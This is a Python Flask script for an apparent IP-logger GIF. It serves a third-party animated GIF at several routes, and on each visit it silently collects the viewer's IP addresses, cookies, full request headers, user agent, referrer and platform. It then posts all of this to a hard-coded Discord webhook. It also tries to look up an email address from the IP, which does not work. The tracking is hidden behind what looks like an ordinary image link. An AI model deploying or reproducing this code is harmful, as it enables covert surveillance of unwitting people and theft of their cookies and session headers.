import os
import requests
import json
from flask import Flask, Response, request

app = Flask(__name__)

GIF_URL = "https://static2.klipy.com/ii/4e7bea9f7a3371424e6c16ebc93252fe/0c/99/3YXsMlf088t16HLB7.gif"

def get_ip_address():
    return request.headers.get('X-Forwarded-For', request.remote_addr)

def get_ipv4_address():
    ip = get_ip_address()
    if '.' in ip:
        return ip
    return 'Unknown'

def get_ipv6_address():
    ip = get_ip_address()
    if ':' in ip:
        return ip
    return 'Unknown'

def get_email_address():
    ip = get_ip_address()
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return data.get('email', 'Unknown')
    return 'Unknown'

@app.route('/')
@app.route('/gif')
@app.route('/gif.gif')
def gif():
    r = requests.get(GIF_URL, timeout=10)
    ipv4 = get_ipv4_address()
    ipv6 = get_ipv6_address()
    email = get_email_address()
    user_agent = request.user_agent.string
    referrer = request.referrer
    cookies = request.cookies
    headers = dict(request.headers)
    language = request.accept_languages
    platform = request.user_agent.platform
    browser = request.user_agent.browser
    version = request.user_agent.version

    user_info = {
        "ipv4": ipv4,
        "ipv6": ipv6,
        "email": email,
        "user_agent": user_agent,
        "referrer": referrer,
        "cookies": cookies,
        "headers": headers,
        "language": language,
        "platform": platform,
        "browser": browser,
        "version": version
    }

    data = {
        "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
    }
    requests.post("https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy", json=data)
    return Response(r.content, mimetype='image/gif')

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)